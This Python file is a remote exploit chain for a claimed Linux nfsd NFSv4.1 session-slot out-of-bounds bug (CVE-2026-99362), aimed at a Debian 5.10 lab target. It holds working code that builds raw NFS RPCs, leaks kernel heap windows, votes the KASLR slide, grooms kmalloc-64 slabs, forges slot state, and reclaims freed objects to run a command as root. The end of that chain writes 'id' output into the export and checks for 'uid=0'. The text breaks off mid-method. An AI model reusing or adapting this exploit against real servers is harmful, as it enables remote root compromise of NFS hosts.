#!/usr/bin/env python3
"""remote_chain.py -- CVE-2026-99362 (nfsd NFSv4.1 session-slot OOB), remote only.

Target 5.10.0-46-cloud-amd64 (Debian 5.10.262-1), lab in lab/README.md.
Interface: NFSv4.1 over TCP/2049.  No /proc/kcore, no SSH, no local file and
no hard-coded runtime address: the only address sources are leaked heap
windows (window-base vote) and the KASLR slide voted from those windows.

P0 bootstrap  EXCHANGE_ID, carrier CREATE_SESSION(maxresp_cached=100, maxreqs=42
              fore channel), RECLAIM_COMPLETE, export file handles, grace poll.
P1 map        victim V = CREATE_SESSION(maxreqs=42); prime 42 slots with
              cachethis=0 (no OOB copy); discover the slot permutation with
              mark(w)=SEQ(w,seqid+1,ct=1,21B tag) and probe(k)=SEQ(k,0x00532700)
              -> 10076 marked / 10063 clean.  Descending-address order: a marked
              slot's cred is GROUP_INFO and must never be stored on again.
P2 anchor     arm a writer whose successor is a slot (corrupt_tag(4096), then a
              42-byte tag with tag[0]=0xFA => sl_status=0xfa2a0000 and
              sl_seqid=0x00532700), replay it -> 4096-byte window; vote the
              window base and calibrate every slot's page offset.
P3 tail       arm the writer at page offset 0xF00: the window then starts at
              0xFA7, so the next physical page begins at blob offset 89 (89 B
              of the slot page, 4007 B of a kmalloc-64 page are visible).
P4 target     pre-groom (conns / 14-gid group_infos), re-leak, classify the
              watched page, require >=3 consecutive live group_infos -> A/S/T.
P5 slide      slide2.vote_slide2 / vote_union over every window collected;
              None => abort before the first free.
P6 land       kfree(A) through a vehicle session, then EXCHANGE_ID +
              CREATE_SESSION(1) on one fresh socket at a time, re-leaking after
              each, until a conn sits at A; that socket is X.
P7 reclaim    free T,S,A (descending address => LIFO allocation A,S,T) and
              refill with layout_A/S/T OPEN owner names; a re-leak drives the
              repair state machine (kfree only chunks that are not ours_live).
P8 trigger    assert the current blob, then close(X) only; read the proof over
              NFS and print PASS/FAIL with the RPC counts and timings.

Offsets are the measured ones (SPEC2.md §7): tag[i] lands at Succ+7+i, so
sl_datalen/opcnt/flags are tag[57]/[61]/[63].  chain2.py supplies the pure
parsers/plans/asserts of SPEC2.md, slide2.py the slide vote.

  python3 remote_chain.py --selftest | --dry-run [BLOB] | --plan | --params
  python3 remote_chain.py HOST [PORT] [--no-trigger] [--json out.json]
"""

import argparse
import json
import os
import socket
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
if HERE not in sys.path:
    sys.path.insert(0, HERE)
import chain2 as C2                      # noqa: E402  (SPEC2.md scaffold)
import slide2 as S2                      # noqa: E402  (KASLR slide vote)

# measured constants -----------------------------------------------------------
MARK_L, MARK_COPY = 21, 68          # aimed_inst1_facts.log:5-6
MARKSEQ = C2.MARKSEQ                # 0x00532700: the seqid a 10067 store leaves
ARM_DATALEN, ARM_COPY = 4096, 100   # lab/README.md:199-206 (cap = maxresp_cached)
SHORT_L, SHORT_TAG0 = 42, 0xFA      # tail_emp.slot_ok_for_replay docstring
REPLAY_STATUS = 0xFA2A0000          # nfserr_replay_cache, LE, at Succ+4
TAG_IN_COPY, STATUS_IN_COPY = 0x20, 0x18     # tag[0] -> copy[0x20] == Succ+7
SLOT_STRIDE, SLOTS_PER_PAGE = 0x60, 42
SLOT_PAGE_USED = SLOTS_PER_PAGE * SLOT_STRIDE        # 0xFC0, 64 B padding after
TAIL_OFF, PRED_OFF = 0xF60, 0xF00   # last slot / its writer (0xF00+0x47+100<0xFC0)
NEXT_PAGE_OFF = 0x1000 - (TAIL_OFF + 0x47)           # 89
C64 = 0x40                          # kmalloc-64 stride == sizeof(nfsd4_conn)
XPT_USERS_OFF, SE_CONNS_OFF = C2.XPT_USERS_OFF, C2.SE_CONNS_OFF
GROUP_INFO = C2.GROUP_INFO
MAXRESP_CACHED, MAXREQS, MAXOPS = 100, 42, 16
UID0, NGIDS, GID0 = C2.UID0, C2.NGIDS, C2.GID0       # 5000 / 14 / 100
UID_VEH = 2000                      # vehicle slots: 0 gids -> kmalloc-8
EXPORT, PROOF = (b"srv", b"nfs", b"shared"), b"r"
CMD = b"id>/srv/nfs/shared/r"       # 20 B == layout_T limit
MARKER = b"uid=0"                   # what the proof file must contain
OP_PUTROOTFH, OP_LOOKUP, OP_GETFH, OP_PUTFH = 24, 15, 10, 22
OP_OPEN, OP_READ, OP_DESTROY, OP_SEQUENCE = 18, 25, 44, 53
OP_EXCHANGE_ID, OP_CREATE_SESSION, OP_RECLAIM_COMPLETE = 42, 43, 58
OP_BIND_CONN = 41
AUTH_NULL, AUTH_UNIX = 0, 1
E_OK, E_GRACE = 0, 10013
E_MISORDERED, E_CONN_NOT_BOUND = C2.E_MISORDERED, C2.E_CONN_NOT_BOUND
E_FALSE_RETRY = C2.E_FALSE_RETRY


# byte / wire helpers ----------------------------------------------------------
def p32(x):
    return struct.pack(">I", x & 0xFFFFFFFF)


def p64(x):
    return struct.pack(">Q", x & 0xFFFFFFFFFFFFFFFF)


def opaque(b):
    return p32(len(b)) + b + b"\x00" * C2.pad4(len(b))


d32, q64 = C2.d32, C2.q64


def cred_null():
    return p32(AUTH_NULL) + p32(0)


def cred_unix(uid, gid, gids=(), host=b"nfs2root"):
    """AUTH_UNIX; 14 gids -> a 64-byte group_info (the bait), 0 gids -> the
    8-byte groups_alloc(0) object, i.e. no kmalloc-64 noise."""
    body = (p32(0) + opaque(host) + p32(uid) + p32(gid) + p32(len(gids)) + b"".join(p32(g) for g in gids))
    return p32(AUTH_UNIX) + p32(len(body)) + body


def rpc_msg(xid, body, cred):
    return (p32(xid) + p32(0) + p32(2) + p32(100003) + p32(4) + p32(1) + cred + p32(0) + p32(0) + body)


def chan_attrs(cached, maxreqs, maxops=MAXOPS):
    return (p32(0) + p32(1048576) + p32(1048576) + p32(cached) + p32(maxops) + p32(maxreqs) + p32(0))


def build_create_session(clid, seq, cached, maxreqs):
    """Fore channel only; the back channel asks for the protocol minimum so nfsd
    never creates a back-channel transport."""
    return (p32(OP_CREATE_SESSION) + p64(clid) + p32(seq) + p32(0)
            + chan_attrs(cached, maxreqs) + chan_attrs(0, 1) + p32(0) + p32(1) + p32(0))


def op_sequence(sid, seqid, cachethis, slot):
    return p32(OP_SEQUENCE) + sid + p32(seqid) + p32(slot) + p32(0) + p32(cachethis)


def op_open(clid, owner):
    """OPEN(CLAIM_FH|NOCREATE): the 64-byte owner name is the kmalloc-64
    allocation (kmemdup in alloc_stateowner) that refills a freed conn."""
    return (p32(OP_OPEN) + p32(0) + p32(1) + p32(0) + p64(clid) + opaque(owner) + p32(0) + p32(4))


def op_read(stateid=b"\x00" * 16, off=0, count=4096):
    return p32(OP_READ) + stateid + p64(off) + p32(count)


def compound(tag, ops):
    return opaque(tag) + p32(1) + p32(len(ops)) + b"".join(ops)


def walk(r):
    """COMPOUND4res -> (status, [(opnum, op_status, result_offset)])."""
    if not r or len(r) < 12:
        return None, []
    off, tl = 4, d32(r, 4)
    off += 4 + tl + C2.pad4(tl)
    n, off = d32(r, off), off + 4
    ops = []
    for _ in range(n):
        if off + 8 > len(r):
            break
        opn, ost = d32(r, off), d32(r, off + 4)
        off += 8
        ops.append((opn, ost, off))
        if ost:
            break
        if opn == OP_SEQUENCE:
            off += 36
        elif opn == OP_GETFH:
            ln = d32(r, off)
            off += 4 + ln + C2.pad4(ln)
        elif opn == OP_READ:
            ln = d32(r, off + 4)
            off += 8 + ln + C2.pad4(ln)
        elif opn == OP_CREATE_SESSION:
            off += 16 + 8 + 56
        elif opn not in (OP_PUTROOTFH, OP_PUTFH, OP_LOOKUP, OP_DESTROY, OP_OPEN):
            break
    return d32(r, 0), ops


class Abort(Exception):
    """A gate failed; the caller disarms and leaves the armed session alone."""


def need(cond, fmt, *a):
    """Gate helper: raise chain2.Refuse when a precondition is missing."""
    if not cond:
        raise C2.Refuse(fmt % a if a else fmt)
    return True


# transport --------------------------------------------------------------------
class Transport:
    """One NFSv4.1/TCP connection.  Tolerant: an error compound status still
    returns the reply body (a replayed slot carries nfserr_replay_cache)."""

    def __init__(self, host, port, stats, kind="ctl", timeout=25.0):
        self.s = socket.create_connection((host, port), timeout=10.0)
        self.s.settimeout(timeout)
        self.xid = 0x60000000 + (os.getpid() & 0xFFF) * 8
        self.stats, self.kind, self.closed = stats, kind, False

    def call(self, body, cred=None, label="rpc"):
        if self.closed:
            raise Abort("transport already closed")
        self.xid = (self.xid + 1) & 0x7FFFFFFF
        msg = rpc_msg(self.xid, body, cred if cred is not None else cred_null())
        self.s.sendall(p32(0x80000000 | len(msg)) + msg)     # last-fragment bit
        self.stats[label] = self.stats.get(label, 0) + 1
        return self.recv()

    def recv(self):
        data, last = b"", False
        while not last:
            h = self.s.recv(4)
            if len(h) < 4:
                return None, b"", b""
            n = struct.unpack(">I", h)[0]
            last, n, part = bool(n & 0x80000000), n & 0x7FFFFFFF, b""
            while len(part) < n:
                got = self.s.recv(n - len(part))
                if not got:
                    return None, b"", b""
                part += got
            data += part
        if len(data) < 24 or data[4:8] != p32(1) or data[8:12] != p32(0):
            return "rpc_reject", b"", data
        off = 20 + ((struct.unpack(">I", data[16:20])[0] + 3) // 4) * 4
        if off + 4 > len(data):
            return None, b"", data
        if d32(data, off) != 0:
            return "accept_stat_%d" % d32(data, off), b"", data
        return d32(data, off + 4), data[off + 4:], data

    def shutdown_write(self):
        try:
            self.s.shutdown(1)          # SHUT_WR: EOF, not a reset
        except OSError:
            pass

    def close(self):
        if not self.closed:
            self.closed = True
            try:
                self.s.close()
            except OSError:
                pass


# client: sessions, carriers, file handles -------------------------------------
class Client:
    """One transport plus the sessions it registered on it."""

    def __init__(self, host, port, stats, tag="c0"):
        self.t = Transport(host, port, stats, tag)
        self.cid, self.seq, self.csseq = None, 1, 0

    def call(self, ops, tag=b"", cred=None, label="rpc"):
        return self.t.call(compound(tag, ops), cred=cred, label=label)

    def exchange_id(self):
        st, body, _f = self.call([p32(OP_EXCHANGE_ID) + p64(int.from_bytes(os.urandom(8), "big"))
                                  + opaque(b"rc-" + os.urandom(7).hex().encode())
                                  + p32(0) + p32(0) + p32(0)], label="exchange_id")
        st2, ops = walk(body)
        need(bool(ops) and not ops[0][1], "EXCHANGE_ID failed (%s/%s)", st, st2)
        self.cid = struct.unpack_from(">Q", body, ops[0][2])[0]
        return self.cid

    def create_session(self, cached, maxreqs, label="create_session"):
        if self.cid is None:
            self.exchange_id()
        self.csseq += 1
        st, body, _f = self.call([build_create_session(self.cid, self.csseq, cached, maxreqs)], label=label)
        st2, ops = walk(body)
        need(bool(ops) and not ops[0][1], "CREATE_SESSION(cached=%d,maxreqs=%d) "
             "failed (%s/%s)", cached, maxreqs, st, st2)
        o = ops[0][2]
        return body[o:o + 16], d32(body, o + 36), d32(body, o + 44)

    def sequence(self, sid, seqid, cachethis, slot, tag=b"", cred=None, label=None):
        st, body, full = self.call([op_sequence(sid, seqid, cachethis, slot)], tag=tag, cred=cred,
                                   label=label or ("store" if cachethis else "seq"))
        return walk(body)[0], body, full

    def keepalive(self, carrier):
        """Renew the lease of the session the whole chain rides on."""
        self.seq += 1
        return self.sequence(carrier, self.seq, 0, 0, label="keepalive")[0]

    def export_fh(self, carrier):
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0), p32(OP_PUTROOTFH)]
                                  + [p32(OP_LOOKUP) + opaque(x) for x in EXPORT]
                                  + [p32(OP_GETFH)], cred=cred_unix(0, 0),
                                  label="export_fh")
        fh = next((body[o + 4:o + 4 + d32(body, o)] for n, s, o in walk(body)[1] if n == OP_GETFH and not s), None)
        need(fh is not None, "export %r not found", b"/".join(EXPORT))
        return fh

    def lookup_fh(self, carrier, dirfh, name):
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0), p32(OP_PUTFH) + opaque(dirfh),
                                   p32(OP_LOOKUP) + opaque(name), p32(OP_GETFH)],
                                  cred=cred_unix(0, 0), label="lookup_fh")
        return next((body[o + 4:o + 4 + d32(body, o)] for n, s, o in walk(body)[1]
                     if n == OP_GETFH and not s), None)

    def open_fh(self, carrier, fh, clid, owner):
        """OPEN(CLAIM_FH); a zero-gid AUTH_UNIX cred keeps the request's only
        kmalloc-64 object the 64-byte owner name."""
        self.seq += 1
        _st, body, _f = self.call([op_sequence(carrier, self.seq, 0, 0),
                                   p32(OP_PUTFH) + opaque(fh), op_open(clid, owner)],
                                  cred=cred_unix(0, 0), label="open")
        st, ops = walk(body)
        return st, next((body[o:o + 16] for n, s, o in ops if n == OP_OPEN and not s), None)

    def wait_grace(self, carrier, fh, clid, tries=40, delay=5.0):
        """NFSv4 grace: OPEN answers NFS4ERR_GRACE (10013) until it is over."""
        for k in range(tries):
            if self.open_fh(carrier, fh, clid, b"grace-%02d" % k)[0] != E_GRACE:
                return k
            time.sleep(delay)
        raise Abort("grace period did not end after %d polls" % tries)

    def reclaim_complete(self, carrier):
        self.seq += 1
        return self.sequence(carrier, self.seq, 0, 0, label="reclaim_complete")[0]


def read_proof(host, port, stats, name=PROOF):
    """Read the proof file through a *fresh* client: the armed session and the
    control transport are never touched by the trigger path."""
    c = Client(host, port, stats, "proof")
    try:
        carrier, _c, _m = c.create_session(MAXRESP_CACHED, 4)
        c.reclaim_complete(carrier)
        fh = c.lookup_fh(carrier, c.export_fh(carrier), name)
        if not fh:
            return None
        _st, sid = c.open_fh(carrier, fh, c.cid, b"proof")
        if not sid:
            return None
        c.seq += 1
        _st2, body, _f = c.call([op_sequence(carrier, c.seq, 0, 0), op_read(sid)],
                                cred=cred_unix(0, 0), label="read")
        return b"".join(body[o + 8:o + 8 + d32(body, o + 4)] for n, s, o in walk(body)[1] if n == OP_READ and not s)
    except (OSError, Abort, C2.Refuse):
        return None
    finally:
        c.t.close()


# store model, window geometry, page records -----------------------------------
def model_seqid(status):
    """sl_seqid a store leaves in its successor, from the reply status: the copy
    starts at Succ-0x19, be32(compound status) lands at copy[0x18] and
    be32(tag length) at copy[0x1c], so sl_seqid = LE32(status_be[1:4] + 0) =
    the status shifted by one byte (10067 -> 0x00532700)."""
    if not isinstance(status, int):
        return None
    b = struct.pack(">I", status & 0xFFFFFFFF)
    return int.from_bytes(bytes([b[1], b[2], b[3], 0]), "little")


def store_payload(tag, status, copy_len):
    """The bytes nfsd copies to writer+0x47 (== Succ-0x19) for a store whose
    reply status is `status`; only the measured anchors are modelled."""
    p = bytearray(copy_len)
    if len(p) >= STATUS_IN_COPY + 8:
        p[STATUS_IN_COPY:STATUS_IN_COPY + 8] = struct.pack(">II", status & 0xFFFFFFFF, len(tag))
        p[TAG_IN_COPY:min(TAG_IN_COPY + len(tag), copy_len)] = \
            tag[:max(0, copy_len - TAG_IN_COPY)]
    return bytes(p)


def apply_store(page, w_off, tag, status, copy_len):
    """Simulate the OOB copy on a 4 KiB slot page (selftest/dry-run only)."""
    start = w_off + 0x47
    pay = store_payload(tag, status, copy_len)
    page[start:start + len(pay)] = pay[:max(0, 0x1000 - start)]
    return start


def slot_records(blob, uid0=UID0, nslots=SLOTS_PER_PAGE):
    """Slot records visible after the successor, on the measured 0x19+0x60k grid.
    The run stops at the first non-slot object (page padding or page boundary),
    which is what makes len() a geometry measurement."""
    out = []
    for j in range(7):
        o = 0x19 + SLOT_STRIDE * j
        if o + C2.SLOT_SIZE > len(blob):
            break
        uid, gid = d32(blob, o + 8), d32(blob, o + 12)
        flavor, gi = d32(blob, o + 0x18), q64(blob, o + 0x10)
        if not (uid0 <= uid < uid0 + nslots) or gid != 0 or flavor not in (0, 1) \
                or not (C2.canon(gi) or gi == GROUP_INFO):
            break
        out.append(dict(o=o, idx=uid - uid0, gi=gi, seqid=d32(blob, o), flags=blob[o + 0x46]))
    return out


def geometry(blob):
    """Where is the successor in its page?  N visible slot records after it =>
    page offset TAIL_OFF - N*0x60; N == 0 is the tail slot, the only case in
    which the next physical page starts at blob offset 89."""
    recs = slot_records(blob)
    succ_off = TAIL_OFF - SLOT_STRIDE * len(recs)
    return dict(records=recs, n=len(recs), succ_off=succ_off, boundary=0x1000 - ((succ_off + 0x47) & 0xFFF),
                tail=(succ_off == TAIL_OFF), window_off=(succ_off + 0x47) & 0xFFF)


def grid_ok(records):
    """Records must sit on one contiguous 0x60 grid (a broken grid means the
    window is not the slot page we think it is)."""
    offs = [r["o"] for r in records]
    return not offs or offs == list(range(offs[0], offs[0] + SLOT_STRIDE * len(offs), SLOT_STRIDE))


class PageView:
    """The 4 KiB physical page that follows the slot page, seen through the leak;
    every chunk address is page_base + 0x40*k."""

    def __init__(self, blob, page_off=NEXT_PAGE_OFF, page_base=None):
        self.page_off, self.page_base = page_off, page_base
        self.raw = bytes(blob[page_off:page_off + 0x1000])

    def __len__(self):
        return len(self.raw)

    def chunk(self, k):
        o = C64 * k
        return None if k < 0 or o + C64 > len(self.raw) else self.raw[o:o + C64]

    def addr(self, k):
        return None if self.page_base is None else self.page_base + C64 * k

    def gi(self, k):
        """('live'|'freed', index) when chunk k is one of our 14-gid group_infos.
        A freed one keeps usage/ngroups and every gid but 6 and 7: the SLUB
        freepointer at +0x20 covers exactly those two."""
        c = self.chunk(k)
        if c is None:
            return None, None
        usage, n = struct.unpack_from("<iI", c, 0)
        if n != NGIDS or not 1 <= usage <= 0xFFFF:
            return None, None
        fp = q64(c, 0x20)
        maybe_free = fp is not None and not (C2.HLO <= fp < C2.HHI)
        gid = lambda i, g: struct.unpack_from("<I", c, 8 + 4 * g)[0] == \
            GID0 + NGIDS * i + g
        for i in range(64):
            if not all(gid(i, g) for g in range(NGIDS) if g not in (6, 7)):
                continue
            if all(gid(i, g) for g in range(NGIDS)):
                return "live", i
            return ("freed", i) if maybe_free else (None, None)
        return None, None

    def kind(self, k):
        """'group_info' | 'freed' | 'conn' | 'zero' | 'foreign' | 'absent'."""
        c = self.chunk(k)
        if c is None:
            return "absent"
        st, _i = self.gi(k)
        if st is not None:
            return "group_info" if st == "live" else "freed"
        if C2.is_conn(c, 0) is not None:
            return "conn"
        return "zero" if c == bytes(C64) else "foreign"

    def conn(self, k):
        c = self.chunk(k)
        return None if c is None else C2.is_conn(c, 0)

    def runs(self, min_len=3):
        """Ascending runs of chunk indices holding live group_infos."""
        out, cur = [], []
        for k in range(len(self.raw) // C64):
            if self.kind(k) == "group_info":
                cur.append(k)
                continue
            out += [cur] if len(cur) >= min_len else []
            cur = []
        return out + ([cur] if len(cur) >= min_len else [])

    def at(self, addr):
        """64 bytes at an absolute page address (None when outside)."""
        return None if self.page_base is None else \
            self.chunk((addr - self.page_base) // C64)


def acquire_target(blob, page_base, min_run=3):
    """A/S/T from the first watched page holding >= min_run consecutive live
    group_infos of ours; A is the lowest address so S/T stay live bait."""
    v = PageView(blob, NEXT_PAGE_OFF, page_base)
    for run in v.runs(min_run):
        if v.addr(run[0]) is not None:
            a = v.addr(run[0])
            return dict(A=a, S=a + C64, T=a + 2 * C64, run=run, view=v, page_base=page_base)
    return None


def plan_forge_pairs(pairs, addrs):
    """Assign three disjoint (src,dst) vehicle pairs to the triple.  free_
    session_slots() walks se_slots[] ascending and the SLUB per-CPU freelist is
    LIFO, so the chunk with the lowest address needs the highest destination
    index; allocation (= OPEN) order is then A,S,T ascending (SPEC2 §3,
    inst2-reclaim.log:44,330)."""
    if len(pairs) < 3:
        raise ValueError("need 3 disjoint (src,dst) pairs, have %d" % len(pairs))
    if len(set(addrs)) != 3:
        raise ValueError("duplicate target address")
    return [dict(name=name, addr=addr, src_idx=src, dst_idx=dst)
            for (src, dst), addr, name in zip(sorted(pairs, key=lambda p: p[1])[:3],
                                              sorted(addrs, reverse=True), "TSA")]


def reclaim_order(frees):
    """LIFO allocation order (= ascending address) for the OPEN spray."""
    return [f["name"] for f in reversed(frees)]


def repair_actions(targets, view, want, freed, max_repairs=6):
    """State machine for the re-leak loop.  Holding its layout -> nothing.  A
    live conn or a live group_info -> abort (a second kfree would be a double
    free / dangle).  Already freed -> abort (never free a chunk twice).
    Anything else -> one kfree + one OPEN."""
    acts = []
    for name in ("A", "S", "T"):
        addr = targets[name]
        data = view.at(addr)
        kind = view.kind((addr - view.page_base) // C64) if data is not None else "absent"
        if data is not None and C2.chunk_matches(data, want[name], name):
            continue
        if addr in freed:
            acts.append(dict(abort="%s@%#x already kfree'd (double free)" % (name, addr)))
        elif kind == "conn":
            acts.append(dict(abort="%s@%#x is still a conn: the forge kfree missed, "
                                   "a second kfree would double free" % (name, addr)))
        elif kind == "group_info":
            acts.append(dict(abort="%s@%#x holds a live group_info again (dangling "
                                   "reference)" % (name, addr)))
        elif len([a for a in acts if "kfree" in a]) >= max_repairs:
            acts.append(dict(abort="repair budget exhausted (%d)" % max_repairs))
        else:
            acts.append(dict(kfree=addr, open=name, why=kind))
    return acts


def disarm_tag():
    """Free-path safe, replay-proof successor state: gi=0 (kfree(NULL)),
    uid/gid 0xFFFFFFFE, datalen 0."""
    return C2.build_disarm()


def slot_ok_for_replay(s):
    """The full replay pre-condition set (tail_emp.slot_ok_for_replay)."""
    return (s["datalen"] == ARM_DATALEN and s["opcnt"] == 1
            and s["flags"] & 0x0F == C2.FLAG_ARMED and s["gi"] == GROUP_INFO
            and s["uid"] == 0xFFFFFFFF and s["status"] == REPLAY_STATUS)


def replay_candidates(status):
    """Seqids worth trying on the armed slot.  NEVER sl_seqid+1: that takes the
    non-replay path and put_group_info(GROUP_INFO) on the RO IDT page."""
    out = []
    for v in (model_seqid(status), C2.arm_seqid(status), 0):
        if v is not None and v not in out:
            out.append(v)
    return out


def store_is_page_safe(w_off, copy_len):
    """A store copies 7+len(tag) bytes at w+0x47; it must not cross into the
    next physical page (that page is our target)."""
    return (w_off + 0x47 + copy_len) <= 0x1000


def find_tail_pair(succ, offsets, nslots=SLOTS_PER_PAGE):
    """(writer, tail) such that Succ(writer) is the slot at offset 0xF60: the
    tail is the chain node with no in-page successor (0xF60+0x60 is the 64-byte
    page padding, never a slot), the writer its predecessor."""
    tails = [k for k in offsets if succ.get(k) is None and offsets.get(k) == TAIL_OFF]
    if len(tails) != 1:
        return None, None
    pred = {k: w for w, k in succ.items() if k is not None}.get(tails[0])
    return (pred, tails[0]) if pred is not None and offsets.get(pred) == PRED_OFF \
        else (None, None)


def chain_from_succ(succ, anchor_idx, anchor_off, nslots=SLOTS_PER_PAGE):
    """Walk the discovered permutation from a calibrated node to label every
    slot with its page offset (0x60 * chain position)."""
    offsets, pred = {anchor_idx: anchor_off}, {k: w for w, k in succ.items() if k}
    for step in (+1, -1):
        cur, seen = anchor_idx, {anchor_idx}
        while True:
            nxt = succ.get(cur) if step > 0 else pred.get(cur)
            if nxt is None or nxt in seen or not 0 <= offsets[cur] + step * \
                    SLOT_STRIDE < 0x1000:
                break
            offsets[nxt] = offsets[cur] + step * SLOT_STRIDE
            seen.add(nxt)
            cur = nxt
    return offsets


def assert_window(blob, base, tail=False):
    """Gate before any target work: this blob is the window we asked for."""
    geo = geometry(blob)
    if base is not None:
        need((base & 0xFFF) == ((geo["succ_off"] + 0x47) & 0xFFF),
             "window base %#x disagrees with succ_off %#x", base, geo["succ_off"])
    if tail:
        need(geo["tail"], "successor is not the page tail (n=%d, off=%#x)", geo["n"], geo["succ_off"])
        need(geo["boundary"] == NEXT_PAGE_OFF, "next page at blob offset %d, "
             "expected %d", geo["boundary"], NEXT_PAGE_OFF)
        need(grid_ok(geo["records"]), "slot grid broken")
    return geo


def padding_identity(anchor_blob, anchor_base, tail_blob):
    """Compare the 64 bytes of slab padding at the end of the slot page
    (0xFC0..0xFFF) between the anchor window and the tail window.  The slab
    never allocates that padding, so an equal block ties both windows to the
    same physical page: an independent check of the arithmetic page base."""
    oa, ot = SLOT_PAGE_USED - (anchor_base & 0xFFF), SLOT_PAGE_USED - 0xFA7
    if oa < 0 or oa + C64 > len(anchor_blob) or ot + C64 > len(tail_blob):
        return None
    return anchor_blob[oa:oa + C64] == tail_blob[ot:ot + C64]


# tunables (--params prints this table) ----------------------------------------
PARAM_SPEC = [("maxresp_cached", MAXRESP_CACHED, "measured: slot_bytes=(100-80)+72=92 -> kmalloc-96, 42 objects/page"),
    ("victim_slots", MAXREQS, "42 == maxreqs; one session fills one page"),
    ("victim_attempts", 3, "[MEASURE] victims per run: the page after the slot page must be ours"),
    ("target_attempts", 2, "re-leaks before giving up on one victim"),
    ("discovery_rounds", 1, "measured 31/42 pairs per round (aimed_inst1_marker.log:5,17)"),
    ("anchor_attempts", 8, "arm+replay tries to get a window-base vote"),
    ("groom", "gi", "[MEASURE] adjacency groom: none|conns|gi|both"),
    ("groom_conns", 64, "[MEASURE] BIND_CONN_TO_SESSION transports"),
    ("groom_gi_sessions", 2, "[MEASURE] 42-slot sessions primed with 14-gid creds (bait pages)"),
    ("vehicles", 4, "created BEFORE the first free (each one allocs a conn)"),
    ("vehicle_slots", 12, "slots per vehicle session (0-gid creds -> kmalloc-8)"),
    ("conn_land_attempts", 64, "[MEASURE] fresh EXCHANGE_ID+CREATE_SESSION sockets until a conn hits A"),
    ("reclaim_opens", 160, "measured: chain_fable used <=160 single OPENs"),
    ("reclaim_rounds", 3, "re-leak/repair passes over A,S,T"),
    ("max_repairs", 6, "[MEASURE] reclaim repair count per position"),
    ("releak_every", 8, "single OPENs between two re-leaks during the spray"),
    ("armed_budget", 60.0, "seconds the leak slot may stay armed"),
    ("carrier_renew", 20.0, "seconds between carrier SEQUENCE renewals"),
    ("proof_wait", 30.0, "seconds to poll the proof file after the trigger"),
    ("datalen", ARM_DATALEN, "forged sl_datalen = window size"),
    ("export", EXPORT, "lab export tuple (lab/README.md)"),
    ("proof", PROOF, "file the helper writes into the export"),
    ("cmd", CMD, "helper command, <=20 bytes (layout_T limit)"),
    ("no_trigger", False, "stop before close(X)"),
]


def make_params(host=None, port=2049, **kw):
    """A plain namespace over PARAM_SPEC (unknown keys are rejected)."""
    bad = [k for k in kw if k not in {n for n, _d, _s in PARAM_SPEC}]
    if bad:
        raise TypeError("unknown parameter(s) %s" % bad)
    p = argparse.Namespace(host=host, port=port)
    for name, default, _note in PARAM_SPEC:
        setattr(p, name, kw.get(name, default))
    return p


# the chain --------------------------------------------------------------------
class Chain:
    """The state machine.  Every irreversible step is preceded by a fresh
    re-leak; a failed gate raises chain2.Refuse and the run disarms."""

    def __init__(self, p, log=print):
        self.p, self._log = p, log
        self.stats, self.t0 = {}, time.time()
        self.rd = dict(phases={}, windows=0, rpc={}, notes=[], risks=[], pass_=False)
        self.cn = Client(p.host, p.port, self.stats, "ctl")
        self.clid = self.carrier = self.fh = self.dirfh = self.vsid = None
        self.victims = []        # abandoned victims: never destroyed (SPEC2 I1)
        self.succ, self.offsets, self.seqid = {}, {}, {}
        self.tainted, self.windows = set(), []
        self.armed = self.armed_at = self.last_blob = self.last_view = None
        self.slot_page = self.win_base = self.anchor_blob = None
        self.vehicles, self.socks = [], []
        self.X = self.slide = None
        self.freed, self.last_renew = set(), time.time()

    def log(self, fmt, *a):
        self._log("%6.1fs %s" % (time.time() - self.t0, fmt % a if a else fmt))

    def gate_budget(self):
        """Keep the armed period short and renew the carrier session."""
        el = 0.0 if self.armed_at is None else time.time() - self.armed_at
        need(el <= self.p.armed_budget, "armed for %.0f s (budget %.0f s)", el, self.p.armed_budget)
        if time.time() - self.last_renew > self.p.carrier_renew:
            self.last_renew = time.time()
            self.cn.keepalive(self.carrier)

    # -- slot primitives -------------------------------------------------------
    def store(self, sid, idx, tag, label="store", succ=None):
        """One cachethis=1 SEQUENCE with `tag`.  Refuses a writer whose successor
        is unknown (it may be the page tail: a 100 B copy there would cross into
        the next page) and a slot whose cred is GROUP_INFO (the store would
        put_group_info() the read-only IDT page)."""
        need((succ if succ is not None else self.succ).get(idx) is not None,
             "store on slot %d with unknown successor (page-tail risk)", idx)
        need((sid, idx) not in self.tainted, "store on slot %d whose cred is GROUP_INFO", idx)
        sq = self.seqid.get((sid, idx), 1)
        st = self.cn.sequence(sid, sq, 1, idx, tag=tag, label=label)[0]
        self.seqid[(sid, idx)] = sq + 1
        return st

    def mark(self, sid, idx):
        """21-byte discovery mark (uid/gid 0xFFFFFFFE, gi=GROUP_INFO); its 68-byte
        copy is page-safe even on the tail slot.  A misordered reply stores
        nothing, so walking the seqid forward is free."""
        sq = self.seqid.get((sid, idx), 1)
        for cand in (sq, sq + 1, sq + 2):
            st = self.cn.sequence(sid, cand, 1, idx, tag=C2.build_mark(MARK_L), label="mark")[0]
            if st != E_MISORDERED:
                self.seqid[(sid, idx)] = cand + 1
                return st
        return st

    def prime(self, sid, n, uid0, ngids, gid0, cachethis=0):
        """One AUTH_UNIX SEQUENCE per slot: a distinct uid + `ngids` gids."""
        ok = 0
        for i in range(n):
            gids = [gid0 + ngids * i + k for k in range(ngids)] if ngids else []
            if self.cn.sequence(sid, 1, cachethis, i, cred=cred_unix(uid0 + i, 0, gids),
                                label="prime")[0] == E_OK:
                ok += 1
                self.seqid[(sid, i)] = 2
        return ok

    # -- arm / replay / re-leak ------------------------------------------------
    def arm(self, sid, w):
        """corrupt_tag(4096) forges sl_datalen/opcnt/flags on Succ(w); the 42-byte
        tag with tag[0]=0xFA then sets sl_status=0xfa2a0000 and leaves
        sl_seqid=0x00532700."""
        need(self.succ.get(w) is not None, "arm on slot %d without successor", w)
        off = self.offsets.get(w)
        if off is not None:
            need(store_is_page_safe(off, ARM_COPY), "arm on slot %d (offset 0x%03x)"
                 " would cross into the next page", w, off)
        return (self.store(sid, w, C2.build_arm(self.p.datalen), "arm1"),
                self.store(sid, w, C2.build_short_tag(), "arm2"))

    def do_replay(self, sid, t, status):
        """Replay the armed slot with the seqid the stores left there."""
        for sq in replay_candidates(status):
            _st, body, _f = self.cn.sequence(sid, sq, 1, t, label="replay")
            if len(body) >= self.p.datalen + 8:
                return body[-self.p.datalen:], sq
        return None, None

    def scan_armed(self, sid, w):
